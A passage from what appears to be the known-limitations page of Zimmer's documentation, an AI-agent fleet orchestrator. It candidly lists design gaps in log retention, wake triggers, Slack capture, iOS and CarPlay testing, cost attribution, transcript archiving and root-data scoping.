pass deletes nothing, and retention stalls for as long as that holds. Nothing in Zimmer produces it —
`logs.created_at` has no writer other than the insert default — but a renumbered sequence or a
partial restore would, and it fails silently apart from the `/health` panel's own blind spot below.
`test "more unexpired rows than the probe window is wide is a documented stall"` pins the boundary
where it is.

The fix for the stall specifically is an index on `logs.created_at`, off which the ceiling could be
read directly instead of binary-searched, and it is still not here. `logs` does now carry
`index_logs_on_level_and_id_and_created_at`, but `created_at` is its third column, so it cannot serve
that read and `ceiling_id` still searches the primary key. That index was added for a different
problem — the verbose batch selector's scan cost, described below — and it does not move this one.

What has changed is the reason. Until 2026-09-06 this page said an index on `logs` was unaffordable
outright, because it would be built during `db:prepare` at container boot inside kamal-proxy's
120-second `deploy_timeout`. That was true of the 124M-row table the retention work was written
against; production's `logs` is now ~3.3M rows, and the boot path is no longer the only place a build
can happen. An index on `logs` is a question of whether it earns its keep on the insert path, not of
whether the deploy survives it — see
[The verbose pass has an index](/operate/background-jobs/#the-verbose-pass-has-an-index-and-why-it-needed-one).

## The verbose retention pass re-walks what it has already deleted

`LogRetentionJob`'s verbose pass restarts each tick at a ceiling near the 7-day boundary and walks
down. Everything it deletes it deletes from the top of that range, so the region just below the
ceiling is the part previous ticks already emptied — and the first batch of the next tick walks over
it again. The prefix grows monotonically, and it does not stop growing when the backlog is gone: with
no expired verbose rows left, the selector walks the whole span below the ceiling to collect the thin
sliver that crossed the window in the last ten minutes, and does it again ten minutes later.

`index_logs_on_level_and_id_and_created_at` makes that walk an index-only scan over just the rows the
pass can delete, which is what took the query off the top of `DatabaseChoke`
([#329](https://github.com/tadasant/zimmer/issues/329)). The re-walk itself is still in the design:
the ceiling is recomputed from scratch every tick and nothing carries across ticks. It is cheap now
rather than absent, and it is bounded by the number of rows the pass will actually delete.

## The log retention panel reports the lowest-id row, not the oldest

`log_retention_health` reads `oldest_log_at` as the `created_at` of the row with the smallest id, not
as `MIN(created_at)` — which, with no index on that column, would be a sequential scan of the very
table the panel exists to say is too big. Under the ordering `LogRetentionJob` assumes the two are
the same reading, and the panel inherits exactly the assumption's blind spot: on a table whose ids
and timestamps disagree (above), a recent row with a low id makes the table look younger than it is,
and the panel can read *Healthy* while expired rows above that row are never collected.

The verbose half of the check is bounded for the same reason — it looks for the oldest `verbose` row
only within the first 25,000 rows by id — so a verbose row stranded past that window is invisible to
it too. Both readings are cheap by construction rather than exhaustive by construction; the intended
signal is "retention is running", not "no expired row exists anywhere".

## Log retention destroys timeline history nobody can regenerate

The rows `LogRetentionJob` deletes are live-referenced: every archived session's timeline renders
them. Past 7 days a session's `verbose` lines — the runtime CLI's raw stdout — are gone, and past 90
days its whole `logs` half of the timeline is. The transcript is unaffected and it is what the
timeline shows by default, so what is actually lost is the `[State Machine]` / process-lifecycle
annotations beside it. There is no archive of them and no way to reconstruct them.

This is the point of the change rather than a defect in it, but it is a real subtraction, and the
windows are the only thing standing between "bounded table" and "history a person wanted". They are
constants on `Log` (`RETENTION`, `VERBOSE_RETENTION`) with no runtime override — changing them is a
deploy, not a setting.

## A held wake can fire into the turn it woke, if that turn runs long

A fired one-time wake now [holds its group](/sessions/triggers/#wake-up-semantics) rather than
destroying it, so an interrupted turn is not left with nothing. The group stays *fireable* for the
duration of that turn, which is what makes it a rescue — and it means a member of it can fire while
the turn is still running.

Two shapes reach it. A deadline backstop set 15 minutes out, on a turn that takes 20. Or a watched
session reaching a second state (`archived` after `needs_input`) while the requester is still working
on the first. In both cases `Trigger#follow_up_session!` sees a `running` session and *queues* the
prompt, so the turn is not interrupted — the requester simply takes one more turn afterwards, on a
wake it would previously never have heard about.

That extra turn is the deliberate trade. The alternative shape of the same race is worse and is what
the old behaviour did: the requester re-arms a watcher for a transition that already happened, and
sleeps on a wake that can never fire. `StrandedSleepRescue` catches that within ~20 minutes; nothing
catches a wait the fleet has silently stopped waiting on.

A held wake is also visible at `/triggers` as an ordinary enabled wake for the length of the turn.
There is no "held" badge — the row is gone again once the turn comes to rest, and adding a UI state
for a window measured in minutes was not worth the surface.

## A recovered follow-up keeps its text and loses its attachments

`metadata["pending_follow_up_prompt"]` is [the slot a resume path reads](/sessions/lifecycle/#and-a-follow-up-the-session-is-still-holding-outranks-it-too)
to deliver an accepted follow-up instead of the recovery nudge, and it holds one string. A follow-up
sent with images or files carries them as arguments of the `AgentSessionJob` it enqueues, not in that
slot — so when the slot is what survives, the text comes back and the attachments do not.

Two paths reach it: `AgentSessionJob#preserve_interrupted_prompt`, handing an interrupted job's
prompt back to the row, and the four automated resumes that read `Session#recovery_turn_prompt` and
call `enqueue_with_prompt` with the prompt alone. The agent is then asked about a screenshot it
cannot see, with nothing in the turn to say one was ever attached.

`Sessions::RequeueSkippedPrompt` does not have this shape — an `EnqueuedMessage` has `images` and
`files` columns, so a prompt parked in the durable queue keeps its attachments. Widening the marker
to a structured value, or routing the hand-back through the queue instead, would close it; neither
was worth doing inside the fix that made the text survive at all, where the alternative was losing
the whole message.

## Nothing bounds the work backlog's pile of parked sessions

[`in_flight`](/operate/work-backlog/#what-in_flight-counts) counts started items whose session is
`running` or `waiting`, so a session parked in `needs_input` holding a finished PR no longer holds a
WIP slot. That is right for the throttle — the alternative ratchets the ceiling shut and stops the
queue draining — but it means nothing counts the parked pile down any more, and nothing else picks
up the slack: `SpotGateService`'s fleet cap measures turns on or awaiting a worker, so parked
sessions are outside it too, and `needs_input` is in `Session::NON_REAPABLE_STATUSES`, so each
parked session holds its repository clone indefinitely.

So if merging stalls for a fortnight, the nightly pull keeps pulling three a night against an
`in_flight` that never rises, `parked` climbs, and the clones accumulate on disk with no reaper.

There is no automatic bound, deliberately: the fix for "the fleet is finishing work nobody is
merging" is to merge it, not to stop the fleet. What ships instead is visibility — `counts.parked`
on every read surface, `status: "parked"` to list the items, a **Parked on a person** section on
[the Issues view](/operate/issues-view/), and prose in `pull_work_backlog_items` telling a groomer
that a growing `parked` pile means go and merge rather than pull more. A ceiling on `parked` that
halts pulling by itself would be the next step if the prose turns out not to be enough.

## A preempted session is invisible until it goes dormant

When a priority session [takes a slot](/sessions/spot-and-priority/#a-priority-session-takes-a-slot),
the spot session it takes it from is *marked* and keeps running until its turn ends — up to
`SpotPreemption::GRACE` (10 minutes), and longer if the fleet keeps falling under its cap and the
mark keeps being released and re-taken.

For that window the mark shows up nowhere but the session's own log. Every surface that explains a
dormant session keys on the session actually being dormant: `SessionWaitingReason` reads
`SpotSessionPause.paused?`, which requires `waiting`; the session page's spot banner is gated on that
reading; and `/inference`'s **preempted by priority work** figure counts the `waiting` queue. So a
human looking at a marked session sees an ordinary running session, and the count on `/inference` can
be zero while three sessions are on their way into the queue.

That is a deliberate trade rather than an oversight — the alternative is a fifth mechanism in
`SessionWaitingReason`, which is a ranking over *dormancies*, for a state that is not one — but it is
a real gap, and the sweep's own log lines are the only place to see it today.

Two smaller edges around the same window:

- `Session::STALE_RETRY_METADATA_KEYS` clears `spot_pause_reason` but not `pending_sleep`, so a
  recovery path that runs against a marked-but-running session strips the record and leaves the sleep
  intent. The session then sleeps into `waiting` with no park record and no wake armed. This is not
  new — `pause_into_spot_queue` without `halt:` has exactly the same window — but preemption makes it
  reachable without anyone asking for it.
- If the fleet keeps flapping across its cap, a session can be marked and released repeatedly without
  ever being preempted. Nothing is lost each time (the release un-charges the ledger), but the log
  gets noisy.

## A fleet-policy change is recorded but never announced

Every persisted change to the spot gate, the concurrency limit and the backlog top-up thresholds
writes a `[FleetPolicy]` line at WARN — see [Every change to both
ceilings is recorded](/sessions/spot-and-priority/#every-change-to-both-ceilings-is-recorded). That
closes the gap where a cap could go back down with no trace at all, but only halfway:

- **Nothing counts the lines and nothing alerts on them.** There is no intended-policy value for a
  health check to compare the live row against, so a revert is reconstructible from one VictoriaLogs
  query and is still not announced to anyone. The symptom remains a fleet quietly running slower than
  its budget supports.
- **`update_column` and `update_all` bypass it**, as they bypass every callback. Nothing in Zimmer
  writes these columns that way — the pollers use both only for their own state columns — but a
  console session reaching for either moves the policy without a record.
- **The `/inference` forms have no stale-submit protection.** Each card posts every field it renders,
  with no `lock_version`, so a page rendered at one moment and submitted at another writes its own
  stale values back over anything changed in between. The audit line makes that visible after the
  fact; it does not prevent it.

## A partly-mapped roster, or an `unknown` genesis, still reads as an affirmative absence

The Human Messages record now distinguishes "no named human spoke" from "capture is not configured
for the channel this work arrived over" — see
[Hierarchy and human messages](/sessions/hierarchy-and-human-messages/#absence-is-only-an-answer-when-capture-could-have-fired).
The check behind that distinction is **deployment-wide**, and it has to be: the message Zimmer did
not record is the one that cannot be consulted, so the question must be answerable without it. It
asks *"could any Slack message have resolved to anybody?"*, not *"was this actor mapped?"*.

Two cases therefore still render as an affirmative absence when they are not one:

- **A partly-mapped roster.** Fill in one human's Slack user ID at `/supervisor/users` and leave the
  other's blank, and Slack counts as instrumented. The unmapped human can then speak on Slack, spawn
  a session, and have the record say *"No message anywhere in this hierarchy was authored by a named
  human"*. Every `reason` string is careful to claim only *"no row maps **any** Slack user ID"*, so
  nothing over-claims in prose — but the empty record is still the affirmative sentence. Map every
  human who can trigger Zimmer, not just the first one.
- **A session whose genesis is `unknown`.** `unknown` means the origin could not be established
  (chiefly rows predating the genesis column), so it maps to no channel and reports no gap. A
  Slack-origin session sitting on `unknown` is invisible to the check.

The two above would need a per-actor signal that does not exist: a Slack message from an unmapped user leaves
no trace anywhere in Zimmer, which is exactly the property being worked around.

An [`mcp_event`](/sessions/triggers/#mcp_event) session errs the other way. It is answered per session
and reads as "could not be established" unless every event that started it was attributed, so an alert
bot's event, a mail and a WhatsApp message all leave that gap though nobody on the roster spoke. A Slack
message edited or deleted before Zimmer reads it back is not recorded. One fire reads back at most 25
messages, for at most about 30 seconds, and stops at Slack's first failure; `McpEventHumanCaptureRetryJob`
asks for the rest over the next hour or so, and a message it never gets stays a gap. An event the other delivery path had claimed and then gave
back is fired without a read-back, and is a gap until the retry job records it. Sessions an event started before attribution
shipped stay gaps; nothing is backfilled. A session something else started, into which a re-use trigger
delivered an event before then, carries no marker and reports none.

The check for software posting as a person is Slack's `bot_id` and `app_id`. A tool driving Slack with a
person's browser session token may leave neither, and would read as the person, on this path and on the
native one alike. The native Slack path does not read a message back, except a reply to a session's DM.

## A Slack answer counts only in the thread of the DM that asked

[A reply to a session's DM](/operate/reaching-the-operator/#answering-a-dm-in-slack) reaches the session
only from that DM's thread. A new top-level DM goes to the router, and so does a reply to a question an
agent posted with a Slack MCP server. The router can pass the words on, but the session then has them
from an agent and not from the person, so it may ask again.

- **A reply Slack will not return in time goes to the router and stays there.** On the pushed-event path
  a late retry records it on the router's session, not on the one that asked, so that one reply never
  does two things. The native Slack paths have no late retry: the router's session keeps a capture gap.
- **A trigger in a burst delivers late.** While the trigger is over its rate cap, an `mcp_event` reply
  waits for the burst to end, like every other event of that trigger.
- **A DM Slack never confirmed is not matched.** Zimmer has no `ts` for an `unconfirmed` DM, so if it did
  arrive, a reply to it goes to the router.
- **An edit made after delivery changes nothing.** The session has the words as first sent.
- **An edited message is nobody's on the record**, on any path. The poller can meet one that was edited
  in the minute before it looked, and then the person has to say it again.
- **DMs sent before this shipped are not matched**, because Zimmer did not keep their `ts`.
- **None of this has run against real Slack.** The tests run the real Slack client against a local server.

## "In flight" still counts two dormant populations it does not name

`counts.in_flight` on the work backlog is every `started` item whose session is `running` or
`waiting`, and the WIP ceiling the groomer pulls against is computed from it. `waiting` covers more
than "queued for a worker": it also covers sessions nothing is advancing at all.

[`spot_held`](/operate/work-backlog/#spot_held-why-a-pull-of-zero-is-not-always-healthy) splits out
the largest of those — sessions the spot gate refused before a turn — so a pull of zero can be read.
Two others are left inside, and both are `waiting` with no agent advancing them:

- a session the **spot ceiling paused mid-run**, resumed by `SpotCeilingSweepJob`
- a session **parked on an auth outage**, resumed by `AuthOutageParkService`

`SpotSessionHold.held_sessions` deliberately excludes both, because each belongs to its own
population with its own resume owner and counting them there would double-count them. The
consequence is that the Issues page's "an agent is still advancing" figure, and the ceiling
arithmetic behind the pull, both overstate by however many of those exist. In practice they are
small and short-lived where the held pile was neither — but the general form of
[#1103](https://github.com/tadasant/zimmer/issues/1103), "a session that has never taken a turn
should perhaps not hold a WIP slot at all, whatever the reason", is not closed.

## The web board has no Merge button and no status summary

The web UI has no **Merge** button. A person authorizes a merge from the [iOS app](/extend/ios-app/)
(`POST /api/v1/sessions/:id/authorize_merge`) or by voice in [Live Mode](/sessions/live/), and
nowhere else (see [Authorizing a merge](/sessions/hierarchy-and-human-messages/#authorizing-a-merge)).
From a browser alone, you cannot sign off a merge.

[Your board](/sessions/board-v2/) draws every session as the flat views' card, so it does not show a
session's [status summary](/sessions/status-summary/), the summary's freshness, the CarPlay-fit chip
or the precedence. To read where a session stands you open it: the summary is in the session page's
Status panel, and the CarPlay-fit control is in its header. `get_user_view` still returns the
summary, the CarPlay fit and the PR's mergeability on every row, so an agent reading the board sees
more than the board shows.

## The Status panel does not say a session its summary names is archived

`get_user_view` and `get_session` add a **Named sessions archived** line when a status summary names
a session that is archived, so a summary still saying "trash session #25061" after 25061 was archived
is not read as pending work (see [Status summary](/sessions/status-summary/)). The session page's
Status panel and the REST API do not: a person reading the panel sees the blurb as written. And
`POST /api/v1/sessions/:id/trash` on an archived session still answers 422, where `action_session`
`archive` now answers **Session Already Archived**.

## Turning CarPlay-ok off does not stick

The car icon on the session page clears the mark when
you turn it off, rather than writing laptop-only. A cleared mark is untagged, so the next time the
session comes to rest Zimmer derives a fresh `auto` mark, and if that says CarPlay-ok the icon is on
again. The only lasting "no" is *Laptop only* behind the chevron. See [CarPlay fit](/sessions/carplay-fit/).

## The board arrives in one piece, after the shell

The dashboard's shell paints first and the board follows in its own request
([how the page loads](/sessions/board-v2/#how-the-page-loads)), but the board itself is still one
response. Every card arrives at once, not the cheap parts first, and most of the HTML is markup that
repeats on every card. A board near the 500-card cap pays for all of it before anything shows.

Opening the dashboard again from another page shows Turbo's cached copy of the old board for a
moment, then the placeholder rows, then the fresh board.

## An iPhone photo reaches the agent as a file, not as an image

The [media split](/sessions/prompt-attachments/#the-media-split) sends HEIC stills and video down
the file path, because `ImageStorageService` sniffs four magic-byte signatures and HEIC is not one
of them. The agent gets a path on disk and can open it; the model does **not** see the picture
inline the way it sees a pasted PNG. Ask "what is in this photo?" about a HEIC and the agent has
to decode it itself before it can answer.

The fix is a transcode to JPEG at upload time, and it is deliberately not here. `libvips` is in the
image but the `image_processing` / `ruby-vips` gems are not, and libvips without `libheif` cannot
read HEIC anyway — so shipping it means a new runtime dependency whose presence in the production
image no test in this repo can prove. Routing to the file path is the behaviour that works at
runtime today, and it is strictly better than the previous one, which rejected the photo outright
with "Could not detect image type - unsupported format".

In practice iOS Safari usually transcodes for us: a still picked from the Photo Library through an
`accept="image/*"` input normally arrives as JPEG and takes the image path. It is a HEIC handed
over verbatim — by Android, by a file picker, by a share sheet — that lands on the file path.

## The phone attach flow is proven under emulation, not on a device

Everything about attaching a photo is verified at a 375px viewport in headless Chrome: the buttons
are on screen, the split routes a HEIC to the file path, the staged image rides along with the
message. What cannot be driven from CI or from an agent session is the part that belongs to the
phone — whether iOS Safari's own sheet actually offers *Photo Library* for a given `accept` string,
and what a real iPhone camera hands back. Those are inferred from the markup, not observed.

`accept="image/*,video/*"` is the documented shape for getting that sheet, and the camera button's
`capture="environment"` is the documented shape for opening the rear camera. If a future iOS
changes either, the tests here stay green and the phone stops working — the only detector is
somebody holding one.

## The iOS app's two sign-ins have not run end to end

On Tadas's deployment the app signs in to the Cloudflare Access edge on the app host
(`/native/access-handoff`), then to Zimmer's OAuth on the web host. Both halves are tested against
stubs: the Rails route against JWTs signed by a test key and a stubbed JWKS, and the app against a
scripted transport. Nothing has run them together against the real Access team, because the app host,
its Access application and `ZIMMER_NATIVE_ACCESS_AUD` are set up in the private companion repo and had
not been applied when the route was written. Until someone signs in on a phone, three things are
inferred rather than observed: that Access forwards `Cf-Access-Jwt-Assertion` on the handoff, that
its JWKS has the shape `JWT::JWK::Set` reads, and that the sheet's Google session carries from one
sign-in into the other.

The route trusts the JWKS it fetches from the team domain over HTTPS. A team domain misconfigured to a
host someone else controls would let that host mint handoffs. The default is Tadas's team, and the
value is read only from the secret chain.

## CarPlay is tested in the Simulator's CarPlay window, not in a car

The CarPlay scene has run in a car: TestFlight builds crashed there, repeatedly, and sometimes spoke
with the system voice ([#1410](https://github.com/tadasant/zimmer/issues/1410)). The causes found
were all ones CarPlay documents: a voice control template with ten states, of which CarPlay keeps
five; template changes made without a completion handler, which CarPlay turns into an exception
when it refuses them; and the call's audio engine restarted on a notification thread while a
hang-up stopped it on the main one. Each now has a Linux test or a source guard, and every iOS
pull request also runs the CarPlay drill: Zimmer in the iOS Simulator's CarPlay window, driven
through the car app (Continue and New; the voice settings from the home's tile, before any call;
the voice settings panel, its choices and Reset to defaults;
a call that cannot connect, its retries and giving up; New; and nothing to continue), failing on any
crash. The car app itself was cut to one flow (open, talk,
mute, end) so there is little left to drive. The drill cannot press Mute, End or the voice settings gear: XCUITest finds
them but no tap, by element or by coordinate, reaches them, so the fixture runs the gear's closure from a background thread,
and a press of the gear is unconfirmed until someone does it in a car. That includes the fix for the
gear crashing the app: the cause is inferred from the call log, not seen on a head unit. A real press
settles it: `carplay.off_main` says CarPlay called off the main thread, and `last_mark` on an
`abandoned` call says how far a tap got. CarPlay's own Back on the
panel is not driven either.

The drill runs a build made with the iOS 26 SDK, on the iOS 26 Simulator (`macos-26`, Xcode 26), while
TestFlight ships one made with the iOS 27 SDK. Xcode 27 has no Simulator app, and Device Hub, which
replaced it, [does not support CarPlay with simulators](https://developer.apple.com/forums/thread/834440).
So the CarPlay code is compiled against the iOS 27 SDK on every pull request and driven only under the
iOS 26 one: a behaviour CarPlay changes for apps linked against iOS 27 is first seen in a car.
The drill's build also means the app must still compile with the iOS 26 SDK: an iOS 27-only symbol,
even behind `if #available`, fails `ios_carplay` and `ios_smoke` unless a compile-time check keeps it out.

The car's home reads what is open when it connects and when you end a call, not while it sits there. A
conversation started on the phone meanwhile leaves the home showing New alone until the next read,
and tapping it ends that conversation. One ended on the phone leaves Continue showing, and the tap
finds nothing, plays the falling notes and starts no call. Continue reaches only an open
conversation, so a conversation that has ended can't be picked up from the car.

The gear ends the call, so a reply in progress is cut off, and the call comes back as a new one. A
write still out when CarPlay's Back leaves the panel, if it then fails, is reported only in the call
log (`settings_write_lost`): there is no panel left to say so on, and the call comes back on the
old value.

The Simulator is not a car. Its CarPlay window has no audio route of a car's own, so the call's
microphone and speaker moving to the car, and the audio engine's restart when they do, are
confirmed only by driving, or by Apple's CarPlay Simulator app with a physical iPhone over USB,
which no CI runner has. The drill's call never connects (CI has no microphone and no OpenAI key),
so a conversation's own states (listening, hearing you, replying) are not driven either, and Send now has never ended a real turn: the drill shows its state on a call that hears nobody and runs its closure, which finds nothing to send. Nor is the microphone permission: the drill's fixture holds every call on a permission prompt nobody answers and draws no system alert, because XCUITest answers a real one Don't Allow whenever a tap finds it up, and a refused microphone makes the car give up at once instead of retrying. `CarPlayTests` covers `LiveRetry`'s give-up rule, but not the step in `CarPlayLive` that treats a refused microphone as not worth retrying: that is in the app target, and nothing tests it. In the Simulator, CarPlay never reconnects Zimmer's scene to a relaunched process
(the window stays blank), so the drill runs in one process; whether a car does the same after
Zimmer crashes or is killed is untested. Opening the CarPlay window needs the Simulator app's GUI and a System Events click, which
GitHub's hosted macOS runners allow; a runner that refuses Accessibility fails the drill rather
than skipping it. Sometimes the Simulator app stops answering at that click and never shows the car;
`ios/bin/ui-test` then kills it and opens it again, up to twice, before any test has started. The app ships no crash reporter, so a crash in the car reaches nobody unless
TestFlight's crash feedback is read in App Store Connect.

The call's connect deadline, its dropped-socket and lost-microphone rules are tested on Linux as
pure rules (`LiveCallHealthTests`), and nothing has driven them against a real interruption, a real
loss of signal or OpenAI's own answer to a ping. A call only trusts a missing pong once it has seen
one, so if OpenAI doesn't answer pings the cost is that a quiet dead socket goes unnoticed until TCP
gives up. `socket.ping` in the call log will say. When the audio system itself is stuck, or a phone
call has it, the falling notes can't play and the failure is only shown, and an engine stuck that way
holds up the calls after it, which time out too until it comes back. If the app is suspended
rather than blocked, nothing it does can run until iOS wakes it, so a deadline fires late.

The call's cues, its microphone watchdog and its call log are tested on Linux as pure rules
(`LiveDiagnosticsTests`), and the call log end to end through the server and the real OTLP
exporter. Neither the sounds nor a stalled microphone have been heard in a car, and how well the
echo canceller removes a cue there is untested. The call log reaches VictoriaLogs only on a
deployment whose log exporter is configured. Elsewhere Zimmer accepts each batch, logs one INFO
line saying how many events it kept, and ships nothing. Events recorded while the phone is offline
wait in a 500-event buffer, and the oldest are dropped first, counted on the next batch. The
buffer is in memory only: events still waiting when iOS terminates the app are lost, which can be
the last seconds of a call that crashed. Only the call's end survives that, as `reason=abandoned` on
the next launch, and at the default telemetry level how long it ran is then accurate to about 5
seconds. On the server, the app's events take at most half the
shared export queue; past that Zimmer sheds them (logged at INFO) so the records that page still fit.

Nothing in the car tells you a session started needing you while you drive: there are no CarPlay
notifications for this category, the car shows no board, and it does not speak unasked. Ask Live
Mode. A Live call from the car is tagged `carplay`, and Zimmer adds a
CarPlay line to the live model's instructions; both are tested against a recorded transport, not
observed in a car.

## No iOS push has been sent to a real phone

`ApnsService` is tested against a recorded transport: the request shape, the provider token, and the
handling of a dead token and an expired provider token. Nothing has sent one to Apple, because the
APNs key does not exist until a human creates it. The HTTP/2 client (`httpx`) has not been seen to
negotiate HTTP/2 with `api.push.apple.com`. Sandbox versus production is decided by the build
configuration (`DEBUG` means sandbox), not read from the signed entitlement. A Release build signed
for development would register with the wrong environment, and its pushes would be refused as
`BadDeviceToken`, which disables the row.

Signing out while offline leaves the phone registered. The app forgets its APNs token whether or not
the unregister call succeeded, and revoking the grant is best-effort too, so a phone that signs out
with no connection keeps receiving pushes until Apple reports its token dead. The alerts carry no
session content, so what leaks is only that something happened.

## The iOS app has never been signed, installed on a device, or opened in Xcode

Everything in [the iOS app](/extend/ios-app/) is proven the way Motet's was before its first upload:
the Swift package is tested on Linux and macOS, and the app is built, archived unsigned and driven on
a simulator in CI. No TestFlight build exists until a human creates the App ID, the App Store Connect
record and the `testflight` environment. Until then, Keychain behaviour on a device, the sign-in sheet
against a real Google login, and cloud signing at export are inferred, not observed. The Xcode
project is hand-written (folder-synchronised groups, no per-file entries) and has only ever been
read by `xcodebuild` on CI.

## The iOS app shows 500 sessions at most, and its Refresh All is the REST one

The app's board views are ordered by the server, but the app reads at most 500 rows of them: the
first five pages of Last Changed, Last Touched and Created, or the one page of Your board and Ranked
(which the web board caps at 500 too). The web UI pages the flat views further; the app's list says
when it is cut. A drag in Ranked names only the rows on screen as its neighbours, so under a status
filter "the top" means above the highest *visible* spot session, which can still sit below a
higher-ranked one the filter hides; the web UI's Ranked view drags within the same filters. Its
Refresh All is
`POST /api/v1/sessions/refresh_all`, which differs from the web UI's button in two ways: it does not
nudge stalled `waiting` sessions, and it re-reads at most 50 transcripts.

## The iOS app's running badge does not age, and it is not at parity yet

The web UI's *Running* badge turns yellow after three minutes without activity and red after ten.
The app's stays green: the list response carries no last-activity time, and `updated_at` moves for
reasons that are not activity, so ageing on it would mislead. The app is also not yet at parity with
the web UI: queued messages, attachments, the new-session form, catalog and model changes,
notifications, triggers, costs and health are still browser-only — see
[Not in the app yet](/extend/ios-app/#not-in-the-app-yet).

A session created from the app is priority by a rule on the create (`POST /api/v1/sessions` writes
`scheduling_class: priority` when the app sends none), not by a genesis of its own: it is recorded
as `api`. So *Derive it* on a phone-created session resolves its class from the `api` genesis — spot,
unless Settings says otherwise — where *Derive it* on a web-created session resolves to priority from
`web_ui`. The two look the same on the page and go different ways.

The Quick Router's page context from the app is five facts off the session's header — id and title,
status, agent root, class, goal — where the web bubble sends the whole page, its DOM reduced to
markdown, up to 20,000 characters. The router sees less of a session from the phone than from the
browser.

## A link to a transcript message in the iOS app does not scroll to it

The web's Status panel rewrites a summary's link to one of the session's own transcript messages
into an in-page `#message-N` anchor (`SessionStatusSummary#summary_markdown`), so a tap scrolls the
transcript. The API sends the stored text. The app opens a link to one of Zimmer's own pages on its
own screen (`ZimmerLink`), but it ignores the `#message-N`. A link to a message in another session
opens that session at its newest message. A link to a message in the session already open opens
the web page in the browser, which scrolls to it.

## A Zimmer page the iOS app has no screen for opens the browser

A link to one of this deployment's pages opens in the app only when the app has a screen for that
page: the board, a session (by id or slug), a new session, the inbox, triggers and one trigger,
token spend, health, CLIs, settings, API keys, and Live. Any other page, such as `/outcomes`,
`/connectors`, a trigger's edit form, `/settings/models`, or the all-in [Costs](/operate/operating-costs/)
page at `/costs`, opens the web UI in the browser.

## Operating costs are only as current and as complete as what was written

The [Costs](/operate/operating-costs/) page is honest about what it knows and no more:

- **Zimmer never calls a vendor's billing API.** Everything beyond its own ledgers arrives through
  `action_operating_costs`, from the daily collection session or by hand. A vendor nobody writes
  about is not on the page, and a vendor whose figures stopped arriving shows a stale date under
  *Sources and freshness*, not an error.
- **The derived figures are estimates.** Live voice is priced from Zimmer's own price table and Pi
  from list price; a real bill written to the same account replaces them, but until then they can
  be off by whatever the vendor's real price differs by.
- **No currency conversion.** A non-USD figure must carry its USD amount; Zimmer does not look up
  rates.
- **Attribution to agent roots is a model, not a measurement.** A connector's vendor (a scraping
  plan, a proxy) sees one Zimmer key and no session, so its cost is split by how many sessions each
  root ran with the server attached, not by what each one actually spent. A subscription is split by
  each root's share of list-price token spend. Both are labelled with their method wherever they
  appear.
- **Months are frozen once split.** The daily job re-splits only the current and previous month;
  an older month is re-split only when new figures for it arrive or a functionality's root claims
  change, so a session deleted since does not quietly move money between roots.
- **The forward rate is a run rate.** It is the trailing 28 days (the newest invoices, for an
  account billed by invoice) times 30.44, or the active subscriptions for an account with no
  metered usage. It does not know about a plan change before it is recorded.
- **A running total spread over a gap is evenly spread.** When a vendor's month-to-date figure is
  first recorded mid-month, or arrives after missed days, its increase is divided equally over the
  days it covers. The month total is exact; the shape inside the gap is flat whatever the real days
  were.
- **Month to date for an account billed in arrears is partly estimated.** Until its invoice
  arrives, the days it has not covered carry its forward rate as an estimate, marked as such. The
  real bill replaces it when it is written.
- **A credit can make a day negative.** A running total that goes down spreads the drop over the
  days since the previous report, so those days, and the trend over them, dip below what was spent.
  A forward rate is floored at zero.
- **Last month for an account billed in arrears reads low until its invoice arrives.** The estimate
  fills only the current month; in the first days of a month, last month and its share from bills
  wait for the bill.
- **An included-usage allowance is per calendar month.** Running-total usage spread across a
  billing cycle that straddles two months is checked against each month's allowance, not the
  cycle's.
- **The iOS app has no screen for it.** `/costs` opens in the browser; the app's *Token Spend*
  screen is the token ledger.

## The transcript archive's deadline cannot stop a run that is stuck

`TranscriptArchiveJob` stops between sessions once its ten-minute `RUN_DEADLINE` has passed
([#1264](https://github.com/tadasant/zimmer/issues/1264)). The check runs only between sessions, so
it bounds a run that is slow, not one that is stuck. Three things are outside it: the session in
flight, the merge (one sequential copy of `latest.zip`, which grows with the
corpus), and any call that blocks forever, such as a wedged disk read or a lock that never comes
back. If a run does hang there, it still holds the `SingletonSweep` slot until the worker container
is replaced. Every deploy replaces it, but nothing in the app can. CronFreshness still pages when
that happens, which is the intended signal. Killing a thread from inside the job is not a safe
alternative, because an interrupted write is exactly what the temp sweep and the atomic rename are
there to survive, not something to cause on purpose.

A merge of an archive over 1 GiB runs every 30 minutes, so `latest.zip` can be up to about 40
minutes behind what the job has already staged. Nothing shows the staged count on its own:
`deferred_count` is as of the last merge. A staged file that will not parse is discarded and its
session read again. An unparseable `latest.zip` is kept as `latest.unreadable.zip`, which nothing
deletes; a second one, while the first is still there, stops the job.

The per-environment directory protects the archive from a development server running current code. A
clone made before that change, a server started with `RAILS_ENV=production`, or one that inherits
`AGENT_TRANSCRIPT_ARCHIVE_DIR` still resolves production's directory. The archive is rebuilt from the
database if that happens, over about a day.

## Root data isolation is a scoping boundary, not an authorization one

The `root_data` tools resolve the namespace from the connection's `session_id`
(`RootData::Namespace`) and accept no namespace argument, so an agent using them as offered only
reaches its own root's records. But the MCP endpoint cannot authenticate which session is calling:
the API key is shared by the whole fleet, and `session_id` is a query parameter
`RuntimeConfigPostProcessor` writes and a caller could rewrite. A session that composed a URL naming
another session's id would read and write that session's root's namespace. Every write stamps
`writing_session_id`, so it would be attributable, not prevented.

Closing it needs a per-session MCP credential, for example an HMAC over the session id minted at
spawn and checked by `McpController`. That would benefit every tool group, not just this one. Until
then, keep secrets and anything sensitive out of root data. See [Root data](/sessions/root-data/).

## Root data counters can be wrong for up to a few hours

`agent_root_record_counters` is what the row cap and the `/health` usage read. It is kept in step by
`RootData::Store` and `RootDataRetentionJob`, in the same transaction as the rows they change. A row
inserted or deleted around those two (raw SQL, a console) leaves the counter wrong until the
retention job's reconcile pass recounts that collection: 25 of the least recently touched counters
an hour, each once it has been quiet for an hour. Until then a too-high count can refuse writes at
the row cap. Deleting a session does not touch its records: `writing_session_id` is nulled and the
record stays.

## The warm clone pool serves one request at a time

`WarmClonePool` (`app/services/warm_clone_pool.rb`) keeps one ready clone per pooled key by default.
Under the `active` scope, a key with 150 or more starts a week gets two. Two Quick Router requests a few seconds apart get one warm start and one cold
one, because the refill `WarmClonePoolReplenishJob` enqueues on the claim takes about as long as the
clone it replaces. Raising `warm_clone_pool_size` trades disk (about 160 MB per clone of
tadasant-internal) for that case. The refill also runs on the `maintenance` lane, so a backed-up
`maintenance` queue delays it, and requests clone cold until it drains. A volume short of space skips the build, so the pool is empty exactly when a disk is filling.

The claim, the catch-up fetch, the refill and the fallbacks are covered against real local git
repositories in the test suite. On the production host, against tadasant-internal (the router root's repository in the production catalog), a cold
